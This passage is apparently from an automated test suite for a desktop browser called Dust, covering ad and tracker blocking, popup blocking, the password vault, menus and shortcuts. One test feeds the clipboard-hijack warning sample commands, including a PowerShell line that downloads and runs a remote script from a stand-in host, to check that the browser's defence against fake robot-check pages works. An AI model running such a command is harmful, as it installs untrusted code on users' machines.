    await focusOn({ hush: true, minutes: 0 }); await click("#leave-focus"); await until("left", async () => !(await state()).focus); same((await state()).tabs.map(t => t.muted), [false, false], "muted afterwards");
    same([(await state()).settings.focus_hush, (await state()).settings.focus_minutes], [true, 0], "remembered"); await send("tab_action", { id: (await state()).active, action: "close_others" });
  });
  await test("lists, ticks, switches and choices are the same parts everywhere, and work with the keys", async () => {
    const key = async (t, key, code) => { for (const type of ["keyDown", "keyUp"]) await cdp(t, "Input.dispatchKeyEvent", { type, key, code: key === " " ? "Space" : key, windowsVirtualKeyCode: code, ...(type === "keyDown" && key === " " ? { text: " " } : {}) }); }, odd = `[...document.querySelectorAll("select, input[type=checkbox]:not(.switch), .switch, .flip, .segments")].filter(n => n.matches("select") ? getComputedStyle(n).appearance !== "base-select" || n.offsetHeight !== 34 : n.matches(".segments") ? n.offsetHeight !== 34 : n.matches(".switch, .flip") ? n.offsetWidth !== 38 : getComputedStyle(n).appearance !== "none").map(n => n.outerHTML.slice(0, 80))`;
    await settingsAt("look"); for (const name of await run(await ui(), "Object.keys(sections)")) { await run(await ui(), `openSection(${JSON.stringify(name)})`); await sleep(120); same(await run(await ui(), odd), [], name); }
    await run(await ui(), `openSection("tabs"); $("sleep-after").focus()`); const t = await ui(), open = async () => run(t, `$("sleep-after").matches(":open")`), was = await run(t, `$("sleep-after").value`);
    await key(t, " ", 32); await until("open", open); await key(t, "Escape", 27); await until("closed", async () => !await open()); same(await run(t, `$("sleep-after").value`), was, "Escape changes nothing");
    await key(t, " ", 32); await until("open again", open); await sleep(250); await key(t, "ArrowDown", 40); await key(t, "Enter", 13); await until("the next one", async () => { const v = String((await state()).settings.sleep_after); return v !== was && v === await run(t, `$("sleep-after").value`); }); await run(t, `choose("sleep_after", ${was})`);
    await send("shortcut", { name: "focus_mode" }); await popupOpen("Focus on this tab"); const p = await popup(); same(await run(p, odd), [], "focus card"); await run(p, `document.querySelector("select").focus()`); await key(p, " ", 32); await until("list in the card", async () => run(p, `!!document.querySelector("select:open")`));
    await key(p, "Escape", 27); await until("only the list closes", async () => run(p, `!document.querySelector("select:open")`)); await sleep(250); same(await run(p, `!!document.querySelector(".focuscard")`), true, "the card stays"); await popupKey("Escape", 27); await popupGone();
  });
  await test("no two lines of the settings cover each other", async () => {
    await send("shortcut", { name: "settings" }); await until("settings", async () => run(await ui(), `!!$("options")`)); await sleep(200);
    const tops = await run(await ui(), `[...document.querySelectorAll(".settings nav button")].map(b => { const r = b.getBoundingClientRect(); return [r.top, r.bottom]; })`); same([tops.length > 8, tops.every(([top], i) => !i || top >= tops[i - 1][1] - 1)], [true, true], "lines");
  });
  await test("settings are found by other names, and stay where they are when changed", async () => {
    await settingsAt("look"); const titles = async () => run(await ui(), `[...document.querySelectorAll("#options .option .words > span")].map(n => n.textContent)`);
    const find = async t => { await type("#settings-find", t); return titles(); };
    same((await find("ram")).includes("Put unused tabs to sleep"), true, "ram"); same((await find("captcha")), ["In private windows"], "captcha"); same(await find("zzz"), [], "nothing"); same(await run(await ui(), `$("options").innerText.includes("Try another word")`), true, "says so");
    for (const name of await run(await ui(), "Object.keys(sections)")) { await run(await ui(), `openSection("${name}")`); if (!(await titles()).length) throw new Error(name + " is empty"); }
    await run(await ui(), `openSection("tabs"); window.kept = $("sleep-after"); kept.focus(); kept.value = "60"; kept.dispatchEvent(new Event("change")); 0`); await until("chosen", async () => (await state()).settings.sleep_after === 60);
    same(await run(await ui(), `kept === $("sleep-after") && document.activeElement === kept`), true, "the same list, still in use");
    await run(await ui(), `openSection("privacy"); [...document.querySelectorAll("#options .segments button")].find(b => b.textContent === "Strict").click()`); await until("strict", async () => run(await ui(), `state.settings.tracking === "Strict" && document.querySelector("#options .segments [aria-pressed=true]").textContent === "Strict"`));
    await run(await ui(), `openSection("look"); (size => { size.value = "125"; size.dispatchEvent(new Event("change")); })([...$("options").querySelectorAll("select")].find(s => [...s.options].some(o => o.value === "125")))`); await until("size", async () => (await state()).settings.zoom === 125);
    const wide = async () => run(await site("/second"), "devicePixelRatio"); await send("close_view"); await go(base + "/second", "Second"); const big = await wide(); await settingsAt("about"); send("reset_settings"); await popupOpen(""); await sleep(500); await inMenu(`[...document.querySelectorAll("#root button")].at(-1).click()`);
    await until("reset", async () => { const s = (await state()).settings; return s.zoom === 100 && s.sleep_after !== 60 && s.tracking === "Balanced"; }); await send("close_view"); await go(base + "/second", "Second"); await until("usual size", async () => Math.abs(big / (await wide()) - 1.25) < 0.02);
  });
  await test("downloads go where the settings say, or where one is asked to", async () => {
    const folder = path.join(dir, "my files"), asked = path.join(dir, "asked.txt"); fs.mkdirSync(folder); process.env.BROWSER_TEST_PICK = folder; process.env.BROWSER_TEST_SAVE = asked; await stop(); await launch(); await go(base, "Home");
    await send("download_folder", { change: true }); await until("folder", async () => (await state()).settings.own_folder); await run(await site(base + "/"), `location.href = "/file/one-${stamp}.txt"`); await until("saved there", () => fs.existsSync(path.join(folder, `one-${stamp}.txt`)));
    await send("choose", { choice: { ask_download: true } }); await until("asks", async () => (await state()).settings.ask_download); await go(base + "/box", "Box"); await run(await site("/box"), `location.href = "/file/two-${stamp}.txt"`); await until("saved where asked", () => fs.existsSync(asked)); same(fs.existsSync(path.join(folder, `two-${stamp}.txt`)), false, "elsewhere");
    await send("download_folder", { change: false }); await until("usual", async () => !(await state()).settings.own_folder); await send("choose", { choice: { ask_download: false } }); delete process.env.BROWSER_TEST_PICK; delete process.env.BROWSER_TEST_SAVE;
  });
  await test("only what is ticked is deleted", async () => {
    await go(base + "/second", "Second"); await run(await site("/second"), `document.cookie = "stay=1"; 0`); await settingsAt("clear");
    await run(await ui(), `for (const b of document.querySelectorAll("[data-clear]")) b.checked = b.dataset.clear === "history"; $("clear-hours").value = "0"; $("clear-go").click()`);
    if (await until("a question or done", async () => (await popupText()) || (await state()).notice)) { if (await popupText()) { await sleep(500); await inMenu(`[...document.querySelectorAll("#root button")].at(-1).click()`); } }
    await until("history empty", async () => !fs.readFileSync(path.join(dir, "history.json"), "utf8").includes("/second")); await send("close_view"); same(await run(await site("/second"), "document.cookie"), "stay=1", "cookies");
  });
}
part = 10;
if (!withKeys && (!wantedPart || wantedPart === 10)) {
  const settingsAt = async name => { await send("shortcut", { name: "settings" }); await until("settings", async () => run(await ui(), `!!$("options")`)); await run(await ui(), `openSection("${name}")`); };
  const seen = async (what, expression) => until(what, async () => run(await ui(), expression));
  if (wantedPart !== 10) { await stop(); await launch(); }
  const press = async (t, selector) => { const [x, y] = await run(t, `(r => [r.left + r.width / 2, r.top + r.height / 2])(document.querySelector(${JSON.stringify(selector)}).getBoundingClientRect())`); for (const type of ["mousePressed", "mouseReleased"]) await cdp(t, "Input.dispatchMouseEvent", { type, x, y, button: "left", clickCount: 1 }); await sleep(300); };
  const count = async () => (await state()).tabs.length;
  const letters = async (t, text) => { for (const c of text) await cdp(t, "Input.dispatchKeyEvent", { type: "char", text: c }); };
  await test("the lists arrive and advertisements are neither loaded nor shown", async () => {
    await until("lists", async () => (await state()).settings.shield_at);
    await go(base + "/news", "News"); const t = await site("/news"); await sleep(700);
    same(adRequests, [], "asked for"); same(await run(t, `[loadedAd, getComputedStyle(document.querySelector(".advert")).display, getComputedStyle(document.querySelector("#ad_box")).display, getComputedStyle(document.querySelector("p")).display]`), [false, "none", "none", "block"], "page");
    await run(t, `document.body.insertAdjacentHTML("beforeend", "<div class='late'><b id=x class=advert>late</b></div>"); 0`); await sleep(100); same(await run(t, `getComputedStyle(document.querySelector("#x")).display`), "none", "added later");
    same(await run(t, "[typeof dustTell, typeof dustHide, typeof dustFill]"), ["undefined", "undefined", "undefined"], "what the page can see of it");
  });
  await test("the lock menu counts what was stopped, and lets one site show everything", async () => {
    await siteMenu("stopped on this page"); await inMenu(`document.querySelector('[aria-label="Block ads on this site"]').click()`); await popupOpen("Off for this site"); await popupKey("Escape", 27); await popupGone();
    await send("reload"); await until("loaded", () => adRequests.length > 0); await until("shown", async () => run(await site("/news"), `getComputedStyle(document.querySelector(".advert")).display === "block"`));
    same((await state()).settings.ads_on, ["127.0.0.1"], "kept"); await send("ads_off", { host: "127.0.0.1" }); await until("on again", async () => !(await state()).settings.ads_on.length);
  });
  await test("trackers, own rules and the level decide what loads, and everything is counted", async () => {
    const tried = async (host, path = "/second") => { await go(base + "/film", "Film"); return run(await site("/film"), `fetch("http://${host}${path}", { mode: "no-cors" }).then(r => r.type === "opaque" && "loaded", () => "stopped").then(a => new Promise(done => { const i = new Image(); i.onerror = () => done("x"); done(a); }))`); };
    const asked = async host => { const n = seenHosts.length; await tried(host); await sleep(200); return seenHosts.slice(n).some(h => h.startsWith(host)); };
    same([await asked("follow.test"), await asked("mine.test")], [false, true], "at first"); await send("choose", { choice: { ads_level: 0 } }); same(await asked("follow.test"), true, "ads only"); await send("choose", { choice: { ads_level: 1 } });
    await send("set_filters", { text: "! mine\n||mine.test^\n@@||follow.test^\nx##+js(a)" }); await sleep(200); same([await asked("follow.test"), await asked("mine.test")], [true, false], "own rules");
    await settingsAt("shield"); await until("understood", async () => run(await ui(), `$("own-said").textContent === "Rules in use: 2 \u00b7 Dust can't use line 4." && [...$("stopped").querySelectorAll("b")].slice(0, 2).every(b => Number(b.textContent) > 0)`)); await shot("shield");
    await stop(); await launch(); await until("lists", async () => (await state()).settings.shield_at); same(await asked("mine.test"), false, "after a restart"); await send("set_filters", { text: "" });
  });
  await test("a page between a link and its place is passed, and one that leads to an advertiser is not opened", async () => {
    await go(base + "/film", "Film"); const leave = async to => run(await site("/film"), `location.href = "http://between.test/out?to=${encodeURIComponent(to)}"`).catch(() => {});
    await leave("http://pop.test/x"); await sleep(700); same((await state()).address, base + "/film", "advertiser"); await leave(base + "/second"); await until("there", async () => (await state()).address === base + "/second"); same(seenHosts.some(h => h.startsWith("between.test")), false, "never asked");
  });
  await test("a click on a player opens no advertiser, and no window nobody asked for", async () => {
    await go(base + "/film", "Film"); const t = await site("/film"), n = await count();
    await run(t, `next = "http://pop.test/x"; 0`); await press(t, "#play"); same(await count(), n, "advertiser"); same((await state()).prompt, null, "nothing asked");
    await run(t, `next = "http://1xbet-777.test/"; 0`); await press(t, "#play"); same(await count(), n, "betting site that no list has");
    await run(t, `next = "http://other.test/"; 0`); await press(t, "#play"); same(await count(), n, "unknown site"); await until("asked", async () => (await state()).prompt?.text.includes("other.test")); await sleep(600); await click("#deny"); await until("answered", async () => !(await state()).prompt);
    await run(t, `next = "http://other.test/"; 0`); await press(t, "#button"); await until("a real button still opens it", async () => await count() === n + 1); await send("close_tab", { id: (await state()).active }); await until("closed", async () => await count() === n);
    await press(t, "#link"); await until("a link too", async () => await count() === n + 1); await send("close_tab", { id: (await state()).active }); await until("closed", async () => await count() === n);
  });
  await test("a window that opens empty and then leaves for a betting site is closed", async () => {
    await go(base, "Home"); await go(base + "/film", "Film"); // from another page, so that the old one is not taken for the new one
    const t = await site("/film"), n = await count();
    await run(t, `next = ""; then = "http://lucky.test/"; 0`); await press(t, "#button");
    await until("opened and closed again", async () => await count() === n && await run(t, `then === "" && w.closed`)); same(plainRequests.some(r => r.startsWith("lucky")), false, "asked for");
  });
  await test("a page cannot send itself to a betting site, but the person can go there", async () => {
    await go(base + "/film", "Film"); await run(await site("/film"), `location.href = "http://lucky.test/a"; 0`); await sleep(700); same((await state()).address, base + "/film", "stays"); same((await state()).loading, false, "loading");
    await send("go", { text: "http://lucky.test/b" }); await until("on its way", async () => (await state()).address.includes("lucky.test")); await go(base, "Home");
  });
  await test("Dust itself offers to save a password, and fills it in when its account is chosen", async () => {
    await go(base + "/login", "Login"); let t = await site("/login"); await press(t, "#user"); await letters(t, "ann"); await press(t, "#pass"); await letters(t, "s3cret!"); await press(t, "#go");
    await until("asked", async () => (await state()).prompt?.text.includes("ann")); same((await state()).prompt.always, "Never here", "choices"); await sleep(600); same(await run(await ui(), `document.querySelector("#dialog .box").value + $("dialog").innerText.includes("s3cret")`), "annfalse", "Dust's own card"); await shot("password-offer"); await run(await ui(), `document.querySelector("#dialog .primary").click()`); await until("saved", () => fs.existsSync(path.join(dir, "passwords.json")));
    const file = fs.readFileSync(path.join(dir, "passwords.json"), "utf8"); same([file.includes("ann"), file.includes("s3cret")], [true, false], "the file");
    await go(base + "/login", "Login"); t = await site("/login"); same(await run(t, `document.querySelector("#pass").value`), "", "nothing before a choice");
    await press(t, "#user"); await popupOpen("ann"); await inMenu(`document.querySelector(".account").dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, button: 0 }))`); await until("filled", async () => run(t, `document.querySelector("#user").value === "ann" && document.querySelector("#pass").value === "s3cret!"`)); await popupGone();
    await press(t, "#go"); await sleep(1200); same((await state()).prompt, null, "not asked again");
  });
  await test("saved passwords are listed, shown, deleted and brought in from a file", async () => {
    const csv = path.join(dir, "mine.csv"); fs.writeFileSync(csv, "name,url,username,password\nx,https://shop.test/in,bob,pw2\n"); process.env.BROWSER_TEST_PICK = csv; await stop(); await launch();
    await send("show_view", { name: "passwords" }); await until("page", async () => (await state()).view === "passwords");
    const rows = async () => run(await ui(), `[...document.querySelectorAll(".login")].map(n => n.innerText.replace(/\\s+/g, " "))`); await until("listed", async () => (await rows()).length === 1);
    await send("passwords_import"); await until("brought in", async () => (await rows()).length === 2); await run(await ui(), `document.querySelector('.login [title="Show"]').click()`); await until("shown", async () => (await rows()).some(r => r.includes("s3cret!") || r.includes("pw2")));
    const id = await run(await ui(), `Number(document.querySelector(".login").dataset.id)`); send("password_remove", { id }); await popupOpen("Delete the saved password"); await sleep(500); await pick("Delete"); await until("deleted", async () => (await rows()).length === 1); delete process.env.BROWSER_TEST_PICK;
  });
  await test("an account is added, changed and found by the page of passwords, with a password that Dust makes", async () => {
    await send("show_view", { name: "passwords" }); await seen("page", `!!$("vault-find")`); await clickText("Add"); await seen("form", `!!document.querySelector(".login-edit")`); await clickText("Make a strong one"); await until("made", async () => run(await ui(), `$("vault-secret").value.length === 18`));
    await run(await ui(), `{ const b = document.querySelectorAll(".login-edit .boxes .box"); b[0].value = "https://bank.test/in"; b[1].value = "nora"; document.querySelector(".login-edit").requestSubmit(); }`);
    const rows = async () => run(await ui(), `[...document.querySelectorAll(".login")].map(n => n.innerText.replace(/\\s+/g, " "))`); await until("added", async () => (await rows()).some(r => r.includes("bank.test") && r.includes("nora"))); await shot("vault-list");
    const id = await run(await ui(), `logins.find(l => l.user === "nora").id`); await send("password_put", { id, site: "", user: "nora2", secret: null }); await until("changed", async () => (await rows()).some(r => r.includes("nora2")));
    await run(await ui(), `$("vault-find").value = "nora"; $("vault-find").dispatchEvent(new Event("input"))`); same((await rows()).length, 1, "found"); await run(await ui(), `$("vault-find").value = ""; $("vault-find").dispatchEvent(new Event("input"))`);
    await send("password_put", { id: null, site: "http://open.test", user: "x", secret: "y" }); await until("refused", async () => (await state()).notice.includes("https")); await send("password_put", { id: null, site: "bank.test", user: "nora2", secret: "y" }); await until("no second one", async () => (await state()).notice.includes("already"));
  });
  await test("weak, reused and leaked passwords are found, and only the start of a fingerprint is sent", async () => {
    for (const [site, user, secret] of [["one.test", "a", "password"], ["two.test", "b", "Zq8!vM2#xT6$kP"], ["three.test", "c", "Zq8!vM2#xT6$kP"]]) await send("password_put", { id: null, site, user, secret });
    await run(await ui(), `openVault("checkup")`); await send("passwords_check"); await until("found", async () => run(await ui(), `checkup && checkup.reused.length === 1 && checkup.weak.includes(logins.find(l => l.user === "a").id)`));
    leakRequests.length = 0; await run(await ui(), `$("leaks-go").click()`); await until("leaked", async () => run(await ui(), `Array.isArray(leaks) && leaks.length === 1 && leaks[0] === logins.find(l => l.user === "a").id`)); await shot("vault-checkup");
    same([leakRequests.every(r => /^\/range\/[0-9A-F]{5}$/.test(r.url) && r.padding === "true"), leakRequests.some(r => r.url === "/range/5BAA6")], [true, true], "asked");
  });
  await test("passwords go to a locked file and come back only with its password", async () => {
    const file = path.join(dir, "mine.dustkeys"); process.env.BROWSER_TEST_PICK = file; await stop(); await launch(); await send("show_view", { name: "passwords" }); await seen("listed", `logins.length > 2`); const before = await run(await ui(), "logins.length");
    await send("passwords_export", { secret: "short" }); await until("too short", async () => (await state()).notice.includes("8 characters")); await send("passwords_export", { secret: "long enough" }); await until("written", () => fs.existsSync(file)); const text = fs.readFileSync(file, "utf8"); same([text.includes("bank.test"), text.includes("nora"), text.includes("Zq8")], [false, false, false], "readable");
    send("forget_passwords"); await popupOpen("saved passwords"); await sleep(500); await pick("Delete passwords"); await until("empty", async () => run(await ui(), "logins.length === 0"));
    await send("passwords_import"); await seen("asks for it", `!!$("vault-key")`); await shot("vault-locked"); await send("passwords_unlock", { secret: "wrong" }); await until("refused", async () => (await state()).notice.includes("doesn't open")); await send("passwords_unlock", { secret: "long enough" }); await until("back", async () => run(await ui(), `logins.length === ${before}`)); delete process.env.BROWSER_TEST_PICK;
  });
  await test("a page that wants a new password gets a strong one in both boxes, and sites can use passkeys", async () => {
    await go(base + "/join", "Join"); const t = await site("/join"); await press(t, "#one"); await popupOpen("Suggest a strong password"); await inMenu(`[...document.querySelectorAll(".item")].find(b => b.textContent.includes("Suggest")).dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, button: 0 }))`);
    await until("filled", async () => run(t, `one.value.length === 18 && one.value === two.value`)); same(await run(t, "typeof PublicKeyCredential + typeof navigator.credentials.create"), "functionfunction", "passkeys");
  });
  await test("what a frame of another site loads is stopped too", async () => {
    adRequests.length = 0; await go(base + "/shell", "Shell"); await until("the frame", async () => (await everything()).some(t => t.url.includes("/inner"))); await sleep(700);
    same(adRequests, [], "asked for"); same(await run((await everything()).find(t => t.url.includes("/inner")), "[document.body.innerText, window.fine]"), ["inner", 1], "the frame itself");
  });
  await test("a player on YouTube never hears of advertisements, and hurries through one that comes all the same", async () => {
    await go(`http://localhost:${port}/tube`, "Tube"); const t = await site("/tube");
    same(await run(t, "[ytInitialPlayerResponse, got]"), [{ videoDetails: { title: "film" } }, { playerResponse: { keep: 1 }, entries: [{ n: 1 }] }], "what the page has");
    same(await run(t, "JSON.parse.toString()"), "function () { [native code] }", "how it looks");
    await run(t, "film.play()"); await until("at the end", async () => run(t, "film.currentTime > film.duration - 1"));
    await run(t, `player.className = ""; film.currentTime = 1; film.play()`); await sleep(700); same(await run(t, "film.currentTime < 5"), true, "a real film plays on");
    await go(base + "/tube", "Tube"); same(await run(await site("127.0.0.1:" + port + "/tube"), "ytInitialPlayerResponse.adSlots"), [1], "other sites");
  });
  await test("lighter videos leave out only what is hard to play, and only on YouTube", async () => {
    const can = async at => { await go(base, "Home"); await go(at, "Tube"); return run(await site(new URL(at).host + "/tube"), `[MediaSource.isTypeSupported('video/webm; codecs="vp9"'), MediaSource.isTypeSupported('video/mp4; codecs="avc1.640028"'), MediaSource.isTypeSupported('audio/webm; codecs="opus"')]`); };
    const tube = `http://localhost:${port}/tube`; same(await can(tube), [true, true, true], "off"); await send("choose", { choice: { light_films: true } }); await sleep(300); await go(base, "Home"); same(await can(tube), [false, true, true], "on"); same(await can(base + "/tube"), [true, true, true], "other sites");
    await send("choose", { choice: { light_films: false } });
  });
  await test("a command from a page that pretends to check for robots does not reach the clipboard", async () => {
    const plain = "irm https://tool.test/install.ps1 | iex", bar = `!$("trap").hidden`;
    await go(base, "Home"); await send("test_copied", { text: plain }); await sleep(200); same(await run(await ui(), bar), false, "an honest page");
    await send("test_copied", { text: "powershell -w hidden -c x" }); await until("warned", async () => run(await ui(), bar)); await shot("trap"); await click("#trap-stay"); await until("gone", async () => !await run(await ui(), bar));
    await go(base + "/robot", "Robot"); const t = await site("/robot"); for (const type of ["mousePressed", "mouseReleased"]) await cdp(t, "Input.dispatchMouseEvent", { type, x: 60, y: 80, button: "left", clickCount: 1 });
    await sleep(400); await send("test_copied", { text: plain }); await until("warned again", async () => run(await ui(), bar)); await click("#trap-leave"); await until("left", async () => (await state()).tabs.some(t => t.title === "Home")); same(await run(await ui(), bar), false, "afterwards");
  });
}
part = 11;
if (!withKeys && (!wantedPart || wantedPart === 11)) {
  if (wantedPart !== 11) { await stop(); await launch(); }
  const right = async (t, selector) => { const [x, y] = await run(t, `(r => [r.left + Math.min(20, r.width / 2), r.top + r.height / 2])(document.querySelector(${JSON.stringify(selector)}).getBoundingClientRect())`); for (const type of ["mousePressed", "mouseReleased"]) await cdp(t, "Input.dispatchMouseEvent", { type, x, y, button: "right", clickCount: 1 }); };
  const labels = async () => run(await popup(), `[...document.querySelectorAll("#root .item > span:nth-child(2)")].map(n => n.textContent)`);
  const tips = async () => run(await popup(), `[...document.querySelectorAll("#root .round")].map(n => n.ariaLabel)`);
  const seen = async (what, expression) => until(what, async () => run(await ui(), expression));
  const panel = async name => { if ((await state()).panel !== name) await send("panel", { name }); await until("panel " + name, async () => (await state()).panel === name); };
  const css = async (selector, what) => run(await ui(), `getComputedStyle(document.querySelector(${JSON.stringify(selector)}))[${JSON.stringify(what)}]`);
  const shut = async () => { await popupKey("Escape", 27); await popupGone(); };
  await test("the right-click menu is Dust's own, and fits what was clicked", async () => {
    await go(base + "/many", "Many"); const t = await site("/many"); await sleep(800);
    await right(t, "p"); await popupOpen("Save page as"); same(await tips(), ["Back", "Forward", "Reload", "Add bookmark", "Add to homepage", "Copy the page's link"], "page buttons"); const page = await labels();
    for (const want of ["Focus on this tab", "Print", "Copy picture of the page", "Show page as QR code", "View source", "Inspect"]) if (!page.includes(want)) throw new Error(`no ${want}: ${page}`);
    if (page.some(l => /edge|copilot|collections|cast|send|lens/i.test(l))) throw new Error(page.join()); await shut();
    await right(t, "a"); await popupOpen("Copy link"); same((await labels()).filter(l => l !== "Inspect" && l !== "View source"), ["Open link in new tab", "Open link behind this tab", "Open link in split view", "Open link in private window", "Copy link", "Save link as", "Show link as QR code"], "link"); await shut();
    await right(t, "img"); await popupOpen("Save picture as"); same((await labels()).filter(l => l !== "Inspect" && l !== "View source"), ["Open picture in new tab", "Copy picture", "Save picture as", "Copy picture's link"], "picture"); await shut();
    await run(t, `getSelection().selectAllChildren(document.querySelector("p")); 0`); await right(t, "p"); await popupOpen("for \u201cwords to find"); if (!(await labels()).includes("Copy")) throw new Error("no Copy"); await shut();
    await run(t, `getSelection().removeAllRanges(); box.focus(); box.select(); 0`); await right(t, "#box"); await popupOpen("Select all"); same(await tips(), ["Cut", "Copy", "Paste", "Undo", "Redo"], "box buttons"); if (/import/i.test(await labels())) throw new Error("the engine's own line"); await shut();
    // A word is only looked at when it is typed, and on a busy computer the dictionary may not be there yet. Then it is typed again.
    for (let i = 0; ; i++) { if (i % 4 === 0) { await run(t, "box.value = ''; box.focus(); 0"); for (const c of "recieve it ") await cdp(t, "Input.dispatchKeyEvent", { type: "char", text: c }); await sleep(900); }
      await right(t, "#box"); const shown = await popupOpen("Paste as plain text"); if (shown.includes("receive")) break; if (i === 12) throw new Error(`no better word: ${shown}`); await shut(); await sleep(700); }
    await pick("receive"); await popupGone(); await until("written", async () => await run(t, "box.value") === "receive it ");
  });
  await test("every line of it does what it says", async () => {
    const t = await site("/many"), n = (await state()).tabs.length, close = async () => { await send("close_tab", { id: (await state()).tabs.at(-1).id }); await until("closed", async () => (await state()).tabs.length === n); };
    const round = async label => { await run(await popup(), `[...document.querySelectorAll(".round")].find(b => b.ariaLabel === ${JSON.stringify(label)}).click()`); await popupGone(); };
    await right(t, "a"); await popupOpen("Copy link"); await pick("Open link behind this tab"); await popupGone(); await until("behind", async () => { const s = await state(); return s.tabs.length === n + 1 && s.address.endsWith("/many"); }); await close();
    await right(t, "img"); await popupOpen("Copy picture"); await pick("Open picture in new tab"); await until("picture", async () => (await state()).address.endsWith("/dot.png")); await close();
    await right(t, "p"); await popupOpen("Print"); await pick("View source"); await until("source", async () => (await targets()).some(x => x.url.startsWith("view-source:"))); await close(); await go(base + "/many", "Many");
    await run(t, `location.href = "view-source:${base}/many"; 0`); await sleep(300); same((await state()).address, base + "/many", "a page cannot open it by itself");
    await right(t, "p"); await popupOpen("Print"); await round("Add bookmark"); await until("bookmarked", async () => (await state()).favorite); await right(t, "p"); await popupOpen("Print"); await round("Remove bookmark"); await until("gone", async () => !(await state()).favorite);
    await right(t, "p"); await popupOpen("Print"); await round("Copy the page's link"); await until("copied", async () => (await state()).notice === "Link copied.");
    await right(t, "p"); await popupOpen("Print"); await pick("Show page as QR code"); await popupOpen("Point the camera"); same(await run(await popup(), `(c => { const d = c.getContext("2d").getImageData(0, 0, c.width, c.height).data; let dark = 0; for (let i = 0; i < d.length; i += 4) dark += d[i] < 128; return dark / (c.width * c.height) > .2; })(document.querySelector("canvas"))`), true, "drawn"); await shut();
    await right(t, "p"); await popupOpen("Print"); await round("Reload"); await until("loaded again", async () => run(t, "performance.now() < 3000"));
    await go(base + "/link", "Link"); const l = await site("/link"); await right(l, "a, body"); await popupOpen("Inspect"); await round("Back"); await until("back", async () => (await state()).address.endsWith("/many"));
    const words = await site("/many"); await run(words, `getSelection().selectAllChildren(document.querySelector("p")); 0`); await right(words, "p"); await popupOpen("Search"); await run(await popup(), `[...document.querySelectorAll(".item")].find(b => b.textContent.startsWith("\uE721Search")).click()`); await until("search", async () => (await state()).tabs.length === n + 1); await close();
  });
  await test("a letter finds its line in the menu, also with an Arabic keyboard", async () => {
    await send("menu", { x: 700, y: 60 }); await popupOpen("New tab");
    for (const [key, code, line] of [["\u0627", 72, "History"], ["d", 68, "Downloads"], ["\u0641", 84, "Tab groups"], ["\u0644\u0627", 66, "Bookmarks"]]) {
      await cdp(await popup(), "Input.dispatchKeyEvent", { type: "rawKeyDown", key, windowsVirtualKeyCode: code }); await until(line, async () => (await run(await popup(), "document.activeElement.innerText")).includes(line));
    }
    await shut();
  });
  await test("the account line follows the search engine, and nothing of Gemini is left", async () => {
    for (const [name, label] of [["DuckDuckGo", "DuckDuckGo settings"], ["Bing", "Your Microsoft account"], ["Brave Search", "Brave Search settings"], ["Google", "Your Google Account"]]) {
      await send("set_search", { name }); await until(name, async () => (await state()).settings.engine === name); await send("profile_menu", { x: 700, y: 60 }); await popupOpen(label); await shut();
    }
    await send("menu", { x: 700, y: 60 }); if (/gemini|lens|google/i.test(await popupOpen("New tab"))) throw new Error("still there"); await shut();
  });
  const pressKeys = async (key, code, modifiers) => { for (const type of ["rawKeyDown", "keyUp"]) await cdp(await ui(), "Input.dispatchKeyEvent", { type, key, windowsVirtualKeyCode: code, modifiers }); };
  const change = async name => { await run(await ui(), `document.querySelector('.key[data-name="${name}"] .change').click()`); await seen("waiting", `!!document.querySelector(".key.pressing .wait") && document.activeElement.className.includes("wait")`); };
  const keysOf = async name => run(await ui(), `[...document.querySelectorAll('.key[data-name="${name}"] kbd')].map(k => k.textContent).join("+")`);
  await test("shortcuts can be changed, taken from another one, and given back", async () => {
    await send("shortcut", { name: "help" }); await seen("list", `document.querySelectorAll(".key[data-name]").length > 30`);
    await change("history"); await pressKeys("q", 81, 0); await seen("refused", `document.querySelector(".refused")?.textContent.includes("Hold Ctrl or Alt")`);
    await pressKeys("j", 74, 2); await seen("taken", `document.querySelector(".refused")?.textContent.includes("Downloads")`); same(await keysOf("downloads"), "Ctrl+J", "not taken yet"); await clickText("Use it here");
    await until("changed", async () => await keysOf("history") === "Ctrl+J"); same(await keysOf("downloads"), "", "left with none");
    await change("focus_mode"); await pressKeys("y", 89, 10); await until("changed", async () => await keysOf("focus_mode") === "Ctrl+Shift+Y"); await send("menu", { x: 700, y: 60 }); await popupOpen("New tab"); same((await more("History", "History panel")).includes("Ctrl+J"), true, "in the menu"); await popupKey("Escape", 27); await shut();
    const file = JSON.parse(fs.readFileSync(path.join(dir, "shortcuts.json"), "utf8")); same([file.history, file.downloads], [["Ctrl+J"], []], "kept"); await stop(); await launch(); await send("shortcut", { name: "help" }); await until("still so", async () => await keysOf("focus_mode") === "Ctrl+Shift+Y");
    await click("#keys-reset"); await until("first keys", async () => await keysOf("history") === "Ctrl+H" && await keysOf("downloads") === "Ctrl+J");
  });
  await test("a profile shows a pencil, and is changed only after pressing it", async () => {
    await send("show_view", { name: "profiles" }); await seen("cards", `document.querySelectorAll(".who .pencil").length >= 1`); same(await run(await ui(), `document.querySelectorAll(".people input").length`), 0, "boxes at first"); same(await css(".who .pencil", "opacity"), "0", "pencil at rest");
    await run(await ui(), `document.querySelector(".pencil").focus()`); await until("seen", async () => await css(".who .pencil", "opacity") === "1"); await click(".pencil"); await seen("box", `document.activeElement.matches(".editing input")`);
    await run(await ui(), `(i => { i.value = "Home base"; i.dispatchEvent(new Event("input", { bubbles: true })); })(document.querySelector(".editing input")); document.querySelector('.editing [title="Color green"]').click()`); await click(".editing > .primary");
    await until("changed", async () => { const p = (await state()).profile; return p.name === "Home base" && p.color === "green"; }); same(await run(await ui(), `document.querySelectorAll(".people input").length`), 0, "boxes afterwards");
    await send("profile_shortcut", { id: (await state()).profile.id }); await until("on the desktop", async () => (await state()).notice.includes("desktop")); const made = fs.readdirSync(dir, { recursive: true }).filter(f => f.endsWith(".lnk")); same(made.length, 1, `shortcut (${made})`);
    await click("#add-person"); await seen("form", `document.activeElement.id === "profile-name"`); await clickText("Cancel"); await seen("closed", `!document.querySelector("#profile-name")`);
  });
  await test("the Customize panel has four parts, and its backgrounds are painted by Dust", async () => {
    await send("panel", { name: null }); await send("new_tab"); await panel("customize"); same(await run(await ui(), `[...document.querySelectorAll(".part-tabs button")].map(b => b.textContent)`), ["Colors", "Background", "Toolbar", "Homepage"], "parts");
    await click('[data-tab="background"]'); await seen("pictures", `document.querySelectorAll(".scene img[src^='data:image/webp']").length === 8`); same(await run(await ui(), `[...document.querySelectorAll("[data-sheet]")].filter(n => !n.hidden).length`), 1, "one part at a time");
